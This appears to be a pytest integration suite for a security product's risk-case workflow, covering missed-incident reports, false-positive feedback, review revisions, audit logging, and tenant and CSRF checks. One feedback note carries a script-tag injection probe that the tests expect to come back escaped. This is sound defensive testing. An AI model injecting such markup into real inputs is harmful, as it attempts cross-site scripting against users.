"""Risk case lifecycle through authenticated HTTP and real PostgreSQL."""

from concurrent.futures import ThreadPoolExecutor
from copy import deepcopy
from html import escape
import json
from pathlib import Path

import pytest
from psycopg.errors import CheckViolation
from psycopg.types.json import Jsonb

from openaidr.core.event import new_id
from openaidr.server import auth, risk_activity, case_brief
from test_inline_guardrail import browser, system as system
from test_ordinary_session_detection import captured, configure, finalize
from test_session_aggregation import action, close_session, deliver, finalized, registered
from test_store import db as db, tenant


def cases(system, query="", user="admin", expected=200):
    reply = browser(system, "GET", "risk-cases" + query, user=user)
    assert reply.status_code == expected, reply.text
    if expected == 200:
        assert reply.headers["cache-control"] == "no-store"
    return reply.json()


def refresh_activity(system, zone="UTC", user="admin"):
    tenant = system.users[user]["tenant_id"]
    risk_activity.request_snapshot(system.db, tenant, zone)
    while risk_activity.refresh_one(system.db, tenant):
        pass
    with system.db.transaction() as conn:
        assert system.db.scalar("""SELECT until IS NOT NULL FROM risk_activity_snapshots
            WHERE tenant_id=$1 AND time_zone=$2 FOR SHARE""", tenant, zone, conn=conn)


def investigate(system, scores=(90, 80), *, account="", device="sensor"):
    value = captured(system, scores, device=device)
    system.db.execute("UPDATE events SET body=jsonb_set(body,'{agent,account}',$2) WHERE session_id=$1",
                      value.id, Jsonb(account))
    state = finalize(system, value)
    return value, state["routing"]["job_id"]


def verdict(system, row, outcome, expected=200, user="admin", context=None, **feedback):
    data = {"outcome": outcome, "version": row["version"], **feedback}
    if context is not None:
        data["review_context"] = context
    reply = browser(system, "PATCH", "risk-cases/" + row["id"], data, user=user)
    assert reply.status_code == expected, reply.text
    return reply.json()


def report_attempt(system, job_id, ordinal=1, report=None):
    attempt_id = new_id()
    report = report or {"title": "Retained result", "summary": "Captured evidence", "status": "finding",
                        "findings": [], "gaps": []}
    system.db.execute("""INSERT INTO session_investigation_attempts(id,tenant_id,job_id,ordinal,state,report,
        claim_token,worker_id,reserved_tokens,reserved_cost_usd,window_start,deadline_at)
        VALUES($1,$2,$3,$4,'completed',$5,$6,'test',1,0.01,now(),now()+interval '1 minute')""",
        attempt_id, system.tenant["id"], job_id, ordinal, Jsonb(report), new_id())
    system.db.execute("UPDATE session_investigation_jobs SET state='completed' WHERE id=$1", job_id)
    return attempt_id


def missed(system, session, description="Observed a missed incident", expected=200, user="admin"):
    reply = browser(system, "POST", "risk-cases/missed",
                    dict(session_id=session, description=description), user=user)
    assert reply.status_code == expected, reply.text
    if expected == 200:
        assert reply.headers["cache-control"] == "no-store"
    return reply.json()


def test_missed_incident_is_visible_without_investigation_and_records_audit(system):
    value = captured(system, (None,))
    # A report does not require enabled detection or available investigation credits.
    tables = ("session_investigation_jobs", "session_snapshots", "findings", "model_usage", "service_credit_receipts")
    before = {t: system.db.scalar(f"SELECT count(*) FROM {t}") for t in tables}
    prefix = "  Analyst evidence: Jev output\n"
    description = prefix + "😀" * (2000 - len(prefix))
    result = missed(system, value.id, description)
    row = result["case"]
    assert result["created"] and row["source"] == "analyst_report"
    assert row["outcome"] == row["workflow_state"] == "review"
    assert row["archived_at"] is None and row["closed_at"] is None
    assert row["peak"] is None and row["report_count"] == 0
    assert row["session_count"] == row["device_count"] == 1
    assert not row["archive_eligible"] and result["reports"] == [] and not result["has_more"]
    report = row["analyst_report"]
    assert report == dict(id=result["report_id"], session_id=value.id, description=description,
                         reporter_id=system.users["admin"]["id"], reporter_name="Admin", reported_at=report["reported_at"])
    assert report["reported_at"] and row["summary"] == description
    assert cases(system, "/" + row["id"])["case"] == row
    # Opening the case page records one page view, for analysts in the case's tenant only.
    def view(path, user="admin"):
        return browser(system, "POST", "audit/page-views", {"path": path}, user=user).status_code
    assert view("/security-cases/" + row["id"].upper()) == 204
    viewed = system.db.one("SELECT * FROM audit_log WHERE action='dashboard.page.view'")
    assert (viewed["target_id"], viewed["details"]) == ("/security-cases/" + row["id"], dict(
        source="browser", resource_type="risk_case", resource_id=row["id"], page="Security case"))
    assert view("/security-cases/" + row["id"], user="owner") == 403
    assert view("/security-cases/" + row["id"], user="foreign") == 404
    assert view("/security-cases/" + new_id()) == 404
    assert view("/security-cases/not-a-case") == 400
    listing = cases(system)
    listed = listing["groups"]["sessions"]["items"][0]
    assert all(listed[key] == row[key] for key in ("id", "source", "analyst_report", "peak", "report_count", "summary"))
    assert listing["groups"]["users"]["total"] == 0
    assert sum(day["review"] for day in listing["charts"]["sessions"]) == 1
    queue = cases(system, "/queue")
    assert queue["total"] == queue["counts"]["attention"] == 1
    assert queue["items"][0]["id"] == row["id"] and not queue["items"][0]["pending"]
    assert queue["items"][0]["severity"] is None
    if "brief" in row:
        assert row["brief"] is None and queue["items"][0]["brief"] is None
    assert before == {t: system.db.scalar(f"SELECT count(*) FROM {t}") for t in tables}
    audit = system.db.one("SELECT * FROM audit_log WHERE action='risk-case.missed'")
    assert audit["tenant_id"] == system.tenant["id"] and audit["actor_id"] == system.users["admin"]["id"]
    assert audit["actor_type"] == "user" and audit["actor_name"] == "Admin"
    assert audit["target_type"] == "risk_case" and audit["target_id"] == row["id"]
    assert audit["details"] == dict(report_id=result["report_id"], session_id=value.id,
                                    description=description, source="analyst_report", created=True)
    # The existing drawer sends review_context even when there are no jobs.
    saved = verdict(system, row, "fp", context=result["review_context"])
    assert saved["case"]["outcome"] == "fp"
    assert system.db.scalar("SELECT completeness FROM risk_case_review_revisions WHERE case_id=$1", row["id"]) == ["missing_report"]
    later = missed(system, value.id)
    assert later["created"] and later["case"]["id"] != row["id"]
    assert cases(system, "/" + row["id"])["case"]["outcome"] == "fp"


@pytest.mark.parametrize("archived_first", [False, True])
def test_missed_incident_keeps_an_incomplete_case_in_the_queue(system, archived_first):
    configure(system)
    value, job = investigate(system)
    system.db.execute("UPDATE session_investigation_jobs SET state='inconclusive',completed_at=now() WHERE id=$1", job)
    case = cases(system)["groups"]["sessions"]["items"][0]
    assert case["archive_eligible"]
    if archived_first:
        response = browser(system, "PATCH", "risk-cases/" + case["id"], {"version": case["version"], "archived": True})
        assert response.status_code == 200, response.text
        assert cases(system, "/queue")["total"] == 0
    updated = missed(system, value.id)["case"]
    assert updated["id"] == case["id"] and updated["archived_at"] is None
    assert not updated["archive_eligible"]
    assert cases(system, "/queue")["items"][0]["id"] == case["id"]
    refused = browser(system, "PATCH", "risk-cases/" + case["id"], {"version": updated["version"], "archived": True})
    assert refused.status_code == 409
    bulk = browser(system, "POST", "risk-cases/archive-incomplete", {})
    assert bulk.status_code == 200 and bulk.json() == {"archived": 0}


def test_missed_incident_reuses_open_case_and_preserves_routing_and_verdict_history(system):
    configure(system)
    value, job = investigate(system)
    report_attempt(system, job)
    row = cases(system)["groups"]["sessions"]["items"][0]
    saved = verdict(system, row, "tp")
    verdict(system, saved["case"], "review")
    shown = cases(system, "/" + row["id"])
    routed = browser(system, "PATCH", "risk-cases/" + row["id"], dict(
        version=shown["case"]["version"], review_context=shown["review_context"], review_routing=dict(
            kind="expected_test", run="Retained exercise", scenario="Reported scenario",
            rationale="Captured dispatch establishes the exercise scope.", source_event_ids=[value.events[0]["id"]])))
    assert routed.status_code == 200, routed.text
    # A new incident restores the case without changing routing or review history.
    system.db.execute("UPDATE risk_cases SET archived_at=now() WHERE id=$1", row["id"])
    stored = system.db.one("SELECT * FROM risk_cases WHERE id=$1", row["id"])
    revisions = system.db.many("SELECT * FROM risk_case_review_revisions WHERE case_id=$1 ORDER BY revision", row["id"])
    first = missed(system, value.id)
    second = missed(system, value.id, "Second analyst report")
    assert not first["created"] and not second["created"]
    assert first["case"]["id"] == second["case"]["id"] == row["id"]
    assert first["report_id"] != second["report_id"]
    assert system.db.scalar("SELECT count(*) FROM risk_case_missed_reports WHERE case_id=$1", row["id"]) == 2
    current = system.db.one("SELECT * FROM risk_cases WHERE id=$1", row["id"])
    assert current == {**stored, "archived_at": None, "version": stored["version"] + 1, "updated_at": current["updated_at"]}
    assert system.db.scalar("SELECT details FROM audit_log WHERE action='risk-case.archive' AND target_id=$1",
                            row["id"]) == {"archived": False, "version": current["version"]}
    assert system.db.many("SELECT * FROM risk_case_review_revisions WHERE case_id=$1 ORDER BY revision", row["id"]) == revisions
    assert system.db.scalar("SELECT count(*) FROM risk_case_jobs WHERE case_id=$1", row["id"]) == 1
    assert second["case"]["analyst_report"]["description"] == "Second analyst report"
    assert all(not audit["details"]["created"] for audit in system.db.many("SELECT details FROM audit_log WHERE action='risk-case.missed'"))


def test_missed_incident_concurrent_reports_share_case_and_later_jobs_attach(system):
    configure(system)
    value = captured(system)
    system.db.execute("UPDATE events SET body=jsonb_set(body,'{host,hostname}',$2) WHERE session_id=$1",
                      value.id, Jsonb("sample-host"))
    with ThreadPoolExecutor(4) as pool:
        results = list(pool.map(lambda n: missed(system, value.id, f"Report {n}"), range(4)))
    ids = {result["case"]["id"] for result in results}
    assert len(ids) == 1 and sum(result["created"] for result in results) == 1
    assert system.db.scalar("SELECT count(*) FROM risk_case_missed_reports") == 4
    # A normal admitted investigation later uses the report's existing case.
    job = finalize(system, value)["routing"]["job_id"]
    case_id = ids.pop()
    assert system.db.scalar("SELECT case_id FROM risk_case_jobs WHERE job_id=$1 AND kind='sessions'", job) == case_id
    assert system.db.scalar("SELECT count(*) FROM risk_cases WHERE kind='sessions'") == 1
    current = cases(system, "/" + case_id)["case"]
    assert (current["identity_kind"], current["reported_user"], current["hostname"]) == (
        "os_user", "reported-user", "sample-host")
    assert cases(system, "?q=sample-host")["groups"]["sessions"]["total"] == 1

    # Only the first investigation replaces the empty identity. A different
    # reported user on later evidence must still make the case unattributed.
    later = deepcopy(value.events[0])
    later["id"] = new_id()
    later["evidence"]["observation_id"] = later["id"]
    later["evidence"]["logical_id"] = new_id()
    system.db.ingest_batch(value.sensor, [later])
    system.db.execute("UPDATE events SET body=jsonb_set(body,'{host,user}',$2),risk=$3 WHERE id=$1",
                      later["id"], Jsonb("another-user"), Jsonb({"status": "scored", "score": 99}))
    next_job = finalize(system, value)["routing"]["job_id"]
    assert next_job != job
    assert system.db.scalar("SELECT case_id FROM risk_case_jobs WHERE job_id=$1 AND kind='sessions'", next_job) == case_id
    current = cases(system, "/" + case_id)["case"]
    assert (current["identity_kind"], current["reported_user"]) == ("mixed", "")


def test_missed_incident_managed_session_uses_registration_subject(system):
    configure(system, risk_threshold="50")
    registration = registered(system)
    _, _, records, _ = action(system, registration, score=90)
    deliver(system, registration, records)
    close_session(system, registration, len(records))
    session = system.db.scalar("SELECT id FROM agent_sessions WHERE registration_id=$1", registration["id"])
    first = missed(system, session)
    assert system.db.scalar("SELECT subject_key FROM risk_cases WHERE id=$1", first["case"]["id"]) == registration["id"]
    job = finalized(system, registration, enabled=True, ready=True)["routing"]["job_id"]
    assert system.db.scalar("SELECT case_id FROM risk_case_jobs WHERE job_id=$1 AND kind='sessions'", job) == first["case"]["id"]
    assert not missed(system, session)["created"]


def test_missed_incident_enforces_tenant_role_csrf_and_input_boundaries(system):
    value = captured(system)
    foreign = missed(system, value.id, user="foreign", expected=404)
    assert foreign == missed(system, new_id(), expected=404)
    missed(system, value.id, user="owner", expected=403)
    # The dashboard confirms reporting support with a read that writes nothing.
    support = browser(system, "GET", "risk-cases/missed", user="admin")
    assert (support.status_code, support.json()) == (200, {"available": True})
    assert browser(system, "GET", "risk-cases/missed", user="owner").status_code == 403
    system.client.cookies.clear()
    payload = dict(session_id=value.id, description="Report")
    assert system.client.post("/api/v1/risk-cases/missed", json=payload,
        headers={auth.CSRF_HEADER: "1"}).status_code == 401
    assert system.client.post("/api/v1/risk-cases/missed", json=payload,
        headers={"Cookie": system.headers["admin"]["Cookie"]}).status_code == 403
    invalid = [{}, {"session_id": value.id}, {**payload, "extra": True}]
    invalid += [{**payload, "session_id": value} for value in (None, 1, [], "invalid")]
    invalid += [{**payload, "description": value} for value in (None, 1, [], "", " \n\t", "a" * 2001, "a\x00b", "\ud800", "\udfff")]
    for data in invalid:
        # ASCII JSON exercises escaped invalid Unicode at the HTTP boundary.
        reply = system.client.post("/api/v1/risk-cases/missed", content=json.dumps(data),
                                   headers={**system.headers["admin"], "Content-Type": "application/json"})
        assert reply.status_code == 400, reply.text
    assert system.db.scalar("SELECT count(*) FROM risk_case_missed_reports") == 0
    assert system.db.scalar("SELECT count(*) FROM risk_cases") == 0
    assert system.db.scalar("SELECT count(*) FROM audit_log WHERE action='risk-case.missed'") == 0
    result = missed(system, value.id, "a" * 2000)
    assert not missed(system, value.id.upper())["created"]
    assert not missed(system, value.id.replace("-", ""))["created"]
    cases(system, "/" + result["case"]["id"], user="foreign", expected=404)
    assert cases(system, user="foreign")["groups"]["sessions"]["items"] == []
    first_context = result["review_context"]
    missed(system, value.id, "Changed analyst evidence")
    verdict(system, result["case"], "tp", context=first_context, expected=409)


def test_false_positive_feedback_lifecycle_payloads_audit_and_download(system):
    configure(system)
    _, job_id = investigate(system)
    report_attempt(system, job_id)
    shown = cases(system)["groups"]["sessions"]["items"][0]
    assert shown["fp_reason"] is None and shown["verdict_note"] is None
    feedbacks = [
        {"fp_reason": "expected_test"},
        {"fp_reason": "benign", "note": 'Approved <script>alert("test")</script> & exact\nJev evidence'},
        {"fp_reason": "detection_error", "note": "Evidence does not show the behavior."},
        {"note": "界😀" * 1000}, {"note": ""}, {},
    ]
    for feedback in feedbacks:
        current = cases(system, "/" + shown["id"])
        before = system.db.one("SELECT * FROM risk_cases WHERE id=$1", shown["id"])
        jobs = system.db.many("SELECT * FROM session_investigation_jobs ORDER BY id")
        saved = verdict(system, current["case"], "fp", context=current["review_context"], **feedback)
        row = saved["case"]
        expected = {"fp_reason": feedback.get("fp_reason"), "verdict_note": feedback.get("note")}
        assert row["number"] == shown["number"]
        assert row["outcome"] == "fp" and row["closed_at"] and row["version"] == current["case"]["version"] + 1
        assert {key: row[key] for key in expected} == expected
        assert row["review_routing"] == before["review_routing"] and row["archived_at"] == before["archived_at"]
        assert system.db.many("SELECT * FROM session_investigation_jobs ORDER BY id") == jobs
        listed = cases(system, "?outcome=fp")["groups"]["sessions"]["items"][0]
        assert {key: listed[key] for key in expected} == expected
        assert cases(system, "/" + row["id"])["case"] == row
        audit = system.db.one("""SELECT * FROM audit_log WHERE action='risk-case.outcome' AND target_id=$1
            ORDER BY at DESC,id DESC LIMIT 1""", row["id"])
        assert audit["tenant_id"] == system.tenant["id"] and audit["actor_id"] == system.users["admin"]["id"]
        assert audit["details"] == {"before": "review", "after": "fp", "version": row["version"], **expected}
        revision = system.db.one("""SELECT * FROM risk_case_review_revisions WHERE case_id=$1
            ORDER BY revision DESC LIMIT 1""", row["id"])
        assert revision["review_context"] == current["review_context"] and revision["completeness"] == []
        download = browser(system, "GET", "risk-cases/" + row["id"] + "/download")
        assert download.status_code == 200 and download.headers["cache-control"] == "no-store"
        if feedback.get("fp_reason"):
            assert feedback["fp_reason"] in download.text
        if feedback.get("note"):
            assert escape(feedback["note"]) in download.text and '<script>alert("test")' not in download.text
        reopened = verdict(system, row, "review")["case"]
        assert reopened["number"] == shown["number"]
        assert reopened["fp_reason"] is None and reopened["verdict_note"] is None and reopened["closed_at"] is None
        assert cases(system, "?outcome=review&group_repeats=true")["groups"]["sessions"]["items"][0]["fp_reason"] is None
        assert system.db.one("""SELECT details FROM audit_log WHERE action='risk-case.outcome' AND target_id=$1
            ORDER BY at DESC,id DESC LIMIT 1""", row["id"])["details"] == {
                "before": "fp", "after": "review", "version": reopened["version"],
                "fp_reason": None, "verdict_note": None}
    user_case = cases(system)["groups"]["users"]["items"][0]
    saved_user = verdict(system, user_case, "fp", fp_reason="benign", note="Independent user verdict")["case"]
    listed_user = cases(system, "?outcome=fp")["groups"]["users"]["items"][0]
    assert all(listed_user[key] == saved_user[key] for key in ("id", "outcome", "fp_reason", "verdict_note"))


def test_false_positive_feedback_rejects_invalid_inputs_without_writes(system):
    configure(system)
    investigate(system)
    row = cases(system)["groups"]["users"]["items"][0]
    before = system.db.one("SELECT * FROM risk_cases WHERE id=$1", row["id"])
    invalid = [{"fp_reason": value} for value in ("unknown", "Expected_test", "", None, 1, [], {})]
    invalid += [{"note": value} for value in (None, 1, [], {}, "a" * 2001, "null\x00character", "\ud800", "\udfff")]
    invalid += [{"outcome": outcome, **feedback} for outcome in ("review", "tp")
                for feedback in ({"fp_reason": "benign"}, {"note": ""}, {"fp_reason": None}, {"note": None})]
    invalid += [{"verdict_note": "Use note on input"}, {"extra": True}, {"archived": True}]
    for feedback in invalid:
        reply = system.client.patch("/api/v1/risk-cases/" + row["id"],
            content=json.dumps({"outcome": "fp", "version": row["version"], **feedback}),
            headers={**system.headers["admin"], "Content-Type": "application/json"})
        assert reply.status_code == 400, reply.text
    assert system.db.one("SELECT * FROM risk_cases WHERE id=$1", row["id"]) == before
    assert system.db.scalar("SELECT count(*) FROM audit_log WHERE action='risk-case.outcome'") == 0
    assert system.db.scalar("SELECT count(*) FROM risk_case_review_revisions") == 0
    oversized = browser(system, "PATCH", "risk-cases/" + row["id"],
                        {"outcome": "fp", "version": row["version"], "note": "a" * (64 << 10)})
    assert oversized.status_code == 413


def test_false_positive_feedback_preserves_version_review_and_tenant_boundaries(system):
    configure(system)
    _, job_id = investigate(system)
    report_attempt(system, job_id)
    current = cases(system)["groups"]["sessions"]["items"][0]
    saved = verdict(system, current, "fp", fp_reason="benign", note="Approved")
    before = system.db.one("SELECT * FROM risk_cases WHERE id=$1", current["id"])
    for user, expected in (("foreign", 404), ("owner", 403)):
        verdict(system, saved["case"], "fp", user=user, expected=expected, fp_reason="expected_test", note="Overwrite")
        for suffix in ("", "/download"):
            assert browser(system, "GET", "risk-cases/" + current["id"] + suffix, user=user).status_code == expected
    assert cases(system, user="foreign")["groups"]["sessions"]["items"] == []
    verdict(system, current, "fp", expected=409, fp_reason="detection_error", note="Stale version")
    system.db.execute("UPDATE session_investigation_attempts SET report=jsonb_set(report,'{summary}','\"Changed\"') WHERE job_id=$1", job_id)
    verdict(system, saved["case"], "fp", context=saved["review_context"], expected=409,
            fp_reason="detection_error", note="Stale report")
    assert system.db.one("SELECT * FROM risk_cases WHERE id=$1", current["id"]) == before
    assert system.db.scalar("SELECT count(*) FROM audit_log WHERE action='risk-case.outcome'") == 1
    assert system.db.scalar("SELECT count(*) FROM risk_case_review_revisions") == 1
    # Feedback can be corrected without changing the FP outcome, using the same version guard.
    changed = verdict(system, saved["case"], "fp", fp_reason="detection_error", note="Corrected")["case"]
    assert changed["fp_reason"] == "detection_error" and changed["verdict_note"] == "Corrected"
    assert changed["version"] == saved["case"]["version"] + 1
    cleared = verdict(system, changed, "tp")["case"]
    assert cleared["fp_reason"] is None and cleared["verdict_note"] is None


def test_false_positive_feedback_migration_preserves_existing_verdicts(system):
    configure(system)
    investigate(system)
    row = cases(system)["groups"]["sessions"]["items"][0]
    verdict(system, row, "fp")
    system.db.execute("ALTER TABLE risk_cases DROP COLUMN fp_reason, DROP COLUMN verdict_note")
    system.db.execute("DELETE FROM schema_migrations WHERE version=170")
    before = system.db.many("SELECT * FROM risk_cases ORDER BY id")
    assert system.db.migrate() == ["0170_risk_case_fp_reason.sql"]
    assert system.db.migrate() == []
    assert system.db.many("SELECT * FROM risk_cases ORDER BY id") == [
        {**item, "fp_reason": None, "verdict_note": None} for item in before]


def test_case_review_keeps_exact_attempts_and_rejects_changed_reports(system):
    configure(system)
    _, job_id = investigate(system)
    first = report_attempt(system, job_id)
    row = cases(system)["groups"]["sessions"]["items"][0]
    shown = cases(system, "/" + row["id"])
    saved = verdict(system, row, "fp", context=shown["review_context"])
    history = system.db.one("SELECT * FROM risk_case_review_revisions WHERE case_id=$1", row["id"])
    assert history["review_context"] == shown["review_context"]
    assert history["review_context"]["reports"][0]["attempt_id"] == first
    assert (history["revision"], history["case_version"], history["outcome"]) == (1, row["version"], "fp")
    assert history["reviewer_id"] == system.users["admin"]["id"] and history["reviewer_name"] == "Admin"
    assert history["reviewed_at"] and history["completeness"] == []
    with pytest.raises(CheckViolation, match="case review revisions are immutable"):
        system.db.execute("UPDATE risk_case_review_revisions SET outcome='tp' WHERE case_id=$1", row["id"])
    # A later attempt changes report selection without changing the case version.
    second = report_attempt(system, job_id, ordinal=2, report={"title": "Later report", "summary": "Partial result",
                            "status": "inconclusive", "gaps": ["Missing context"], "findings": []})
    verdict(system, saved["case"], "tp", context=saved["review_context"], expected=409)
    assert system.db.one("SELECT * FROM risk_case_review_revisions WHERE case_id=$1", row["id"]) == history
    current = cases(system, "/" + row["id"])
    assert current["review_context"]["reports"][0]["attempt_id"] == second
    # Even content changing under one attempt ID invalidates what was displayed.
    system.db.execute("UPDATE session_investigation_attempts SET report=jsonb_set(report,'{summary}','\"Changed output\"') WHERE id=$1", second)
    verdict(system, current["case"], "tp", context=current["review_context"], expected=409)
    current = cases(system, "/" + row["id"])
    confirmed = verdict(system, current["case"], "fp", context=current["review_context"])
    assert confirmed["case"]["version"] == current["case"]["version"] + 1
    revisions = system.db.many("SELECT * FROM risk_case_review_revisions WHERE case_id=$1 ORDER BY revision", row["id"])
    assert [item["revision"] for item in revisions] == [1, 2]
    assert revisions[0] == history
    assert revisions[1]["review_context"] == current["review_context"]
    assert revisions[1]["completeness"] == ["report_gaps"]
    # Reopening is its own workflow outcome, not a new benign or model label.
    verdict(system, confirmed["case"], "review", context=confirmed["review_context"])
    assert system.db.scalar("SELECT outcome FROM risk_case_review_revisions WHERE case_id=$1 AND revision=3", row["id"]) == "review"
    assert system.db.scalar("SELECT count(*) FROM findings") == 0


def test_case_review_marks_missing_and_partial_context_and_preserves_legacy_clients(system):
    configure(system)
    for _ in range(21):
        investigate(system)
    row = cases(system)["groups"]["users"]["items"][0]
    shown = cases(system, "/" + row["id"])
    assert shown["review_context"]["report_count"] == 21 and len(shown["review_context"]["reports"]) == 20
    saved = verdict(system, row, "fp", context=shown["review_context"])
    before = system.db.one("SELECT * FROM risk_case_review_revisions WHERE case_id=$1", row["id"])
    assert before["completeness"] == ["partial_case", "missing_report"]
    assert all(item["attempt_id"] is None and item["report_sha256"] is None for item in before["review_context"]["reports"])
    # Late completion of an already attached member does not rewrite a closed review.
    report_attempt(system, shown["reports"][0]["job_id"])
    assert system.db.one("SELECT * FROM risk_case_review_revisions WHERE case_id=$1", row["id"]) == before
    legacy = verdict(system, saved["case"], "tp")
    revision = system.db.one("SELECT * FROM risk_case_review_revisions WHERE case_id=$1 AND revision=2", row["id"])
    assert revision["review_context"] is None and revision["completeness"] == ["legacy_unbound"]
    verdict(system, legacy["case"], "tp")
    assert system.db.scalar("SELECT count(*) FROM risk_case_review_revisions WHERE case_id=$1", row["id"]) == 2
    system.db.execute("DELETE FROM risk_cases WHERE id=$1", row["id"])
    assert system.db.scalar("SELECT count(*) FROM risk_case_review_revisions WHERE case_id=$1", row["id"]) == 0


def test_case_review_validates_membership_tenant_and_concurrent_submissions(system):
    configure(system)
    _, job_id = investigate(system)
    report_attempt(system, job_id)
    row = cases(system)["groups"]["users"]["items"][0]
    shown = cases(system, "/" + row["id"])
    verdict(system, row, "tp", user="foreign", context=shown["review_context"], expected=404)
    forged = deepcopy(shown["review_context"])
    forged["reports"][0]["snapshot_id"] = new_id()
    verdict(system, row, "tp", context=forged, expected=409)
    forged["reports"] = []
    verdict(system, row, "tp", context=forged, expected=400)
    investigate(system)
    verdict(system, row, "tp", context=shown["review_context"], expected=409)
    current = cases(system, "/" + row["id"])
    analyst = system.db.create_user(system.tenant["id"], "second-analyst@example.test", "Second analyst", "hash", "owner")
    system.headers["analyst"] = {"Cookie": auth.CONSOLE_COOKIE + "=" + system.db.create_session(analyst["id"], system.tenant["id"]),
                                 auth.CSRF_HEADER: "1"}
    def save(submission):
        user, outcome = submission
        return browser(system, "PATCH", "risk-cases/" + row["id"], {
            "version": current["case"]["version"], "outcome": outcome,
            "review_context": current["review_context"],
        }, user=user).status_code
    with ThreadPoolExecutor(2) as pool:
        assert sorted(pool.map(save, (("admin", "tp"), ("analyst", "fp")))) == [200, 409]
    assert system.db.scalar("SELECT count(*) FROM risk_case_review_revisions WHERE case_id=$1", row["id"]) == 1
    reviewer = system.db.one("SELECT reviewer_id,outcome FROM risk_case_review_revisions WHERE case_id=$1", row["id"])
    assert reviewer["reviewer_id"] == (system.users["admin"]["id"] if reviewer["outcome"] == "tp" else analyst["id"])
    assert system.db.scalar("SELECT count(*) FROM audit_log WHERE action='risk-case.outcome'") == 1


def test_risk_lists_use_current_tenant_detection_threshold(system):
    refresh_activity(system)
    snapshot = cases(system, "?view=activity")["activity_snapshot"]
    for threshold in (70, 82):
        settings = configure(system, selection_policy="risk_budget", action_risk_threshold=threshold)
        for view in ("activity", "cases"):
            data = cases(system, "?view=" + view)
            assert data["selection_policy"] == settings["selection_policy"]
            assert data["detection_threshold"] == settings["action_risk_threshold"]
            if view == "activity":
                assert data["activity_snapshot"] == snapshot
        assert cases(system, "?view=activity", user="foreign")["detection_threshold"] == 70
    configure(system, selection_policy="legacy", risk_threshold="250")
    for view in ("activity", "cases"):
        data = cases(system, "?view=" + view)
        assert data["selection_policy"] == "legacy"
        assert data["detection_threshold"] is None


def test_top_activity_includes_uninvestigated_sessions_and_reported_users(system):
    configure(system)
    values = [captured(system, scores, device=device) for scores, device in (
        ((65,), "sensor"), ((40,), "peer_sensor"), ((20,), "sensor"),
        ((0,), "peer_sensor"), ((None,), "sensor"), ((None, "90", -1, 101), "peer_sensor"),
        ((10,), "sensor"), ((9,), "peer_sensor"),
    )]
    for value in values:
        system.db.execute("UPDATE events SET body=jsonb_set(body,'{agent,account}',$2) WHERE session_id=$1",
                          value.id, Jsonb(""))
    for value in values[:2]:
        system.db.execute("UPDATE events SET body=jsonb_set(body,'{agent,account}',$2) WHERE session_id=$1",
                          value.id, Jsonb("person@example.test"))
    # A mixed-identity session remains visible, but is not attributed to a user.
    system.db.execute("UPDATE events SET body=jsonb_set(body,'{host,user}',$2) WHERE id=$1",
                      values[5].events[0]["id"], Jsonb("different-user"))
    for value in values:
        assert finalize(system, value)["routing"]["status"] == "below_threshold"
    old = captured(system, (100,))
    system.db.execute("UPDATE events SET time=now()-interval '40 days' WHERE session_id=$1", old.id)
    # A recently active session must not inherit a score from outside the window.
    old_event = deepcopy(values[4].events[0])
    old_event["id"] = new_id()
    old_event["evidence"]["observation_id"] = old_event["id"]
    system.db.ingest_batch(values[4].sensor, [old_event])
    system.db.execute("UPDATE events SET time=now()-interval '40 days',risk=$2 WHERE id=$1",
                      old_event["id"], Jsonb({"status": "scored", "score": 100}))
    foreign = captured(system, (99,), device="foreign_sensor")
    before = {table: system.db.scalar(f"SELECT count(*) FROM {table}") for table in (
        "risk_cases", "risk_case_jobs", "session_investigation_jobs", "session_snapshots", "model_usage",
    )}
    refresh_activity(system, "America/Los_Angeles")
    refresh_activity(system)
    refresh_activity(system, user="foreign")
    data = cases(system, "?view=activity&time_zone=America%2FLos_Angeles")
    assert data["view"] == "activity" and data["groups"]["sessions"]["total"] == 8
    assert [row["peak"] for row in data["groups"]["sessions"]["items"]] == [65, 40, 20, 10, 9]
    second = cases(system, "?view=activity&sessions_offset=5")
    assert [row["peak"] for row in second["groups"]["sessions"]["items"]] == [0, None, None]
    assert any(row["identity_kind"] == "mixed" for row in second["groups"]["sessions"]["items"])
    users = data["groups"]["users"]["items"]
    assert len(users) == 2
    assert users[0]["reported_user"] == "reported-user"
    assert users[0]["accounts"] == ["person@example.test"]
    assert (users[0]["peak"], users[0]["session_count"], users[0]["device_count"], users[0]["session_id"]) == (65, 4, 1, values[0].id)
    assert len({row["id"] for row in users if row["identity_kind"] == "os_user"}) == 2
    assert cases(system, "?view=activity&q=person")["groups"]["sessions"]["total"] == 2
    assert cases(system, "?view=activity&q=%25")["groups"]["sessions"]["total"] == 0
    assert all(sum(bin[key] for bin in data["charts"][kind]) == 0 for kind in ("sessions", "users") for key in ("review", "tp", "fp"))
    assert cases(system)["groups"]["sessions"]["total"] == 0
    assert cases(system, "?view=activity", user="foreign")["groups"]["sessions"]["items"][0]["session_id"] == foreign.id
    cases(system, "?view=activity", user="owner", expected=403)
    assert system.client.get("/api/v1/risk-cases?view=activity").status_code == 401
    for query in ("?view=invalid", "?view=activity&outcome=tp", "?view=activity&day=2026-10-21"):
        cases(system, query, expected=400)
    assert before == {table: system.db.scalar(f"SELECT count(*) FROM {table}") for table in before}


def test_top_activity_includes_managed_scores_without_investigation(system):
    configure(system, enabled=False)
    registration = registered(system)
    action(system, registration, 25)
    refresh_activity(system)
    data = cases(system, "?view=activity")
    assert data["groups"]["sessions"]["total"] == 1
    assert data["groups"]["sessions"]["items"][0]["peak"] == 25
    assert system.db.scalar("SELECT count(*) FROM session_investigation_jobs") == 0


def test_activity_identity_conflicts_and_missing_fields(system):
    configure(system, risk_threshold="1")
    expected = {}
    for accounts, users, kind, reported_user in (
        (("same", None), ("same", "same"), "os_user", "same"),
        (("Alice", "alice"), ("os-user", "os-user"), "os_user", "os-user"),
        (("account-only@example.test", ""), (None, ""), "unknown", ""),
        (("müller", "müller"), ("first", "second"), "mixed", ""),
        (("", None), ("Zoë", "Zoë"), "os_user", "Zoë"),
    ):
        value = captured(system, (10, 20))
        for event, account, user, hostname in zip(value.events, accounts, users, (None, "host")):
            system.db.execute(
                "UPDATE events SET body=jsonb_set(jsonb_set(body,'{agent,account}',$2),'{host}',$3) WHERE id=$1",
                event["id"], Jsonb(account), Jsonb({"user": user, "hostname": hostname}),
            )
        expected[value.id] = (kind, reported_user, "host", 20)
        finalize(system, value)
    refresh_activity(system)
    data = cases(system, "?view=activity")
    assert data["groups"]["sessions"]["total"] == len(expected)
    assert {row["session_id"]: (row["identity_kind"], row["reported_user"], row["hostname"], row["peak"])
            for row in data["groups"]["sessions"]["items"]} == expected
    assert data["groups"]["users"]["total"] == 3
